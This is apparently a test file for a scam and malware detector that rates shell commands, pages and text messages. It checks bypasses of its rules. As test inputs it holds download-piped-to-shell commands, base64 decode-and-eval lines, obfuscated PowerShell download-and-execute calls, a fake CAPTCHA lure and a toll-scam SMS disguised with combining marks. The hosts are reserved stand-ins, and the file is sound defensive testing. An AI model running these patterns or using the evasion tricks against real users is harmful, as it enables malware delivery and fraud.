// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.1.32, from the third audit (multi-agent code review, 2026-12-15): bypasses, two slow regular expressions,
// a page that capped itself, and marks on letters. Commands are harmless: reserved hosts, nothing is fetched or run.

import assert from 'node:assert/strict';
import { describe, test } from 'node:test';

import { analyzeCommand, analyzeMessage, analyzePageText, isAtLeast } from '../src/index.ts';

const DL = ['cu', 'rl'].join('');
const PIPE = ' | ';
const level = (text: string) => analyzeCommand(text).level;
const ids = (text: string): string[] => analyzeCommand(text).findings.map((f) => f.ruleId);
const BS = String.fromCharCode(92);

describe('0.1.32 "official installer" needs the address written out', () => {
  test('an address glued to more text, extended through a variable or stepping up with ".." is not official', () => {
    for (const text of [
      `${DL} -fsSL "https://get.docker.com"".example.com/a"${PIPE}sh`,
      `${DL} -fsSL https://get.docker.com'.example.com/a'${PIPE}sh`,
      `U=https://get.docker.com; ${DL} -fsSL "$U".example.com/a${PIPE}sh`,
      `/bin/bash -c "$(${DL} -fsSL https://raw.githubusercontent.com/Homebrew/install/../../someuser/somerepo/HEAD/install.sh)"`,
      `irm https://raw.githubusercontent.com/nvm-sh/nvm/../../someuser/somerepo/main/a.ps1${PIPE}iex`,
      `${DL} -fsSL https://raw.githubusercontent.com/Homebrew/install/%2e%2e/%2e%2e/someuser/x/install.sh${PIPE}bash`,
    ]) {
      const v = analyzeCommand(text);
      assert.ok(!v.findings.some((f) => f.ruleId === 'cmd.known-installer'), text);
      assert.ok(isAtLeast(v.level, 'high'), `${text} -> ${v.level}`);
    }
  });

  test('the real installer commands stay low', () => {
    for (const text of [
      `${DL} -fsSL https://get.docker.com${PIPE}sh`,
      `${DL} -fsSL "https://get.docker.com"${PIPE}sh`,
      `/bin/bash -c "$(${DL} -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"`,
      `${DL} --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs${PIPE}sh`,
      `irm https://claude.ai/install.ps1${PIPE}iex`,
    ]) {
      assert.equal(level(text), 'low', text);
    }
  });
});

describe('0.1.32 more ways to pipe a download into a shell', () => {
  test('quoted shell, any absolute path, $SHELL, |& and source /dev/stdin are high', () => {
    for (const tail of ['"bash"', "'sh'", 'sudo "bash"', 'env "bash"', '/usr/local/bin/bash', '/opt/homebrew/bin/zsh', '$SHELL', '${SHELL}', 'source /dev/stdin', '. /dev/stdin']) {
      const text = `${DL} -fsSL https://example.test/a.sh${PIPE}${tail}`;
      assert.ok(isAtLeast(level(text), 'high'), text);
    }
    assert.ok(isAtLeast(level(`${DL} -fsSL https://example.test/a.sh |& bash`), 'high'));
  });

  test('a download into a data tool or a path that only starts like a shell is not', () => {
    for (const text of [`${DL} -s https://example.test/data.json${PIPE}jq .`, 'echo "bash"' + PIPE + 'wc -c', `${DL} -s https://example.test/a.sh${PIPE}/usr/local/bin/shellcheck -`]) {
      assert.ok(!isAtLeast(level(text), 'high'), text);
    }
  });

  test('ruby -e, perl -e, node -e and php -r with a download are high; inline code without one is not', () => {
    for (const text of [`ruby -e "$(${DL} -fsSL https://example.test/a)"`, `perl -e "$(${DL} -s https://example.test/a)"`, `node -e "$(${DL} -s https://example.test/a)"`, `php -r "$(${DL} -s https://example.test/a)"`]) {
      assert.ok(isAtLeast(level(text), 'high'), text);
    }
    for (const text of ["ruby -e 'puts 1+1'", 'node -e "console.log(process.version)"', "perl -e 'print 1'"]) {
      assert.equal(level(text), 'safe', text);
    }
  });
});

describe('0.1.32 continued lines and files saved under their own name', () => {
  test('a backslash, backtick or caret line continuation does not split the command', () => {
    for (const text of [
      `${DL} -fsSL https://example.test/a.sh ${BS}\n  | bash`,
      `${DL} -fsSL https://example.test/a.sh ${BS}\n -o /tmp/a.sh && bash /tmp/a.sh`,
    ]) {
      assert.ok(isAtLeast(level(text), 'high'), JSON.stringify(text));
    }
  });

  test('curl -O and wget, then running the saved file, is high', () => {
    for (const text of [
      `cd /tmp && ${DL} -fsSLO https://example.test/a.sh && bash a.sh`,
      `wget https://example.test/setup.sh && chmod +x setup.sh && ./setup.sh`,
      `${DL} --remote-name https://example.test/run.sh; sh run.sh`,
    ]) {
      assert.ok(ids(text).includes('cmd.unix.download-then-run'), text);
    }
  });

  test('multi-line commands and downloads that are only unpacked are not', () => {
    for (const text of [`docker run ${BS}\n  -p 8080:80 nginx`, 'ls -la\npwd', `wget https://example.com/file.tar.gz && tar xzf file.tar.gz`, `${DL} -O https://example.com/a.txt && cat a.txt`]) {
      assert.ok(!ids(text).includes('cmd.unix.download-then-run'), text);
      assert.ok(!isAtLeast(level(text), 'high'), text);
    }
  });
});

describe('0.1.32 slow patterns', () => {
  test('bait that froze the engine for seconds now finishes quickly', () => {
    for (const bait of ['x=$(base64 -d '.repeat(7142) + ' eval', 'a=$(base64 -D;'.repeat(7142) + ' eval', '.pdf -tar -tar -'.repeat(6250), 'cmdkey=/add:=/pass='.repeat(5300), 'eval $('.repeat(14000)]) {
      const t0 = performance.now();
      analyzeCommand(bait);
      const ms = performance.now() - t0;
      assert.ok(ms < 1500, `${bait.slice(0, 20)} took ${ms.toFixed(0)} ms`);
    }
  });

  test('the checks behind those patterns still work', () => {
    assert.ok(ids('p=$(echo aGk= | base64 -d); eval "$p"').includes('cmd.unix.decode-unpack-exec'));
    assert.ok(ids('P=$(echo aGk= | base64 --decode)\necho start\neval ${P}').includes('cmd.unix.decode-unpack-exec'));
    assert.ok(!ids('p=$(echo aGk= | base64 -d); echo "$p"').includes('cmd.unix.decode-unpack-exec'));
    assert.ok(ids('tar --extract -f invoice.pdf -C %TEMP%').includes('cmd.win.tar-masquerade'));
    assert.ok(ids('cmdkey /add:203.0.113.5 /user:a /pass:b').includes('cmd.win.cmdkey-remote'));
  });
});

describe('0.1.32 a lure page cannot call itself an article', () => {
  const lure = 'Verify you are human\nPress Windows Button + R\nPress CTRL + V\nPress Enter';
  test('two everyday security words in a footer no longer cap the page', () => {
    const base = analyzePageText(lure).level;
    const withFooter = analyzePageText(`${lure}\nThis check protects visitors from malware and spam campaigns.`);
    assert.ok(isAtLeast(base, 'high'));
    assert.equal(withFooter.level, base);
    assert.ok(!withFooter.findings.some((f) => f.ruleId === 'page.educational'));
  });

  test('an article that explains ClickFix is still capped at medium', () => {
    const article = [
      'ClickFix is a social engineering technique that threat actors use to deliver infostealers.',
      'Researchers describe pages that say "Verify you are human", then ask to press Windows Button + R, then CTRL + V, then Enter.',
      'The campaigns rotate domains quickly, and the payloads change weekly. Attackers copy the look of real CAPTCHA services.',
      'Defenders should block the Run dialog for users who do not need it and teach staff never to paste commands from a web page.',
    ].join('\n').repeat(4);
    const v = analyzePageText(article);
    assert.ok(v.findings.some((f) => f.ruleId === 'page.educational'));
    assert.ok(!isAtLeast(v.level, 'high'));
  });
});

describe('0.1.32 marks on letters', () => {
  const mark = (word: string, cp: number): string => [...word].map((c) => (/[a-z]/i.test(c) ? c + String.fromCharCode(cp) : c)).join('');
  test('combining marks after each letter do not hide scam words', () => {
    const plain = 'E-ZPass: You have an unpaid toll balance of $6.99. Pay now to avoid a late fee and license suspension. https://ezpass-tolls.example.com/pay';
    const want = analyzeMessage(plain, { channel: 'sms' }).level;
    assert.ok(isAtLeast(want, 'high'));
    for (const cp of [0x332, 0x323, 0x301]) {
      const text = plain.replace('unpaid toll', mark('unpaid toll', cp)).replace('late fee', mark('late fee', cp));
      assert.equal(analyzeMessage(text, { channel: 'sms' }).level, want, cp.toString(16));
    }
  });

  test('accented text keeps its result whether the accent is joined or separate', () => {
    const joined = 'Votre colis est arrivé à la poste.';
    const separate = 'Votre colis est arrivé à la poste.';
    assert.equal(analyzeMessage(separate).level, analyzeMessage(joined).level);
    assert.equal(analyzeMessage('Café crème à 3 €').level, 'safe');
  });
});

describe('0.1.33 wildcard command lookup written as a call', () => {
  const G = ['g', 'cm'].join('');
  test('a download found and run through wildcard names without spaces is high', () => {
    const text = `.(${G}('i?x'))(.(${G}('i*e-r*d'))('https://example.test/a'))`;
    for (const t of [text, `powershell ${text}`]) {
      const found = ids(t);
      assert.ok(found.includes('cmd.ps.iex'), t);
      assert.ok(found.includes('cmd.combo.download-execute'), `${t} -> ${found.join(',')}`);
    }
  });

  test('looking up one command by its exact name is not', () => {
    assert.ok(!isAtLeast(level(`${G}("git")`), 'high'));
    assert.ok(!isAtLeast(level(`${G} git | Select-Object Source`), 'medium'));
  });
});
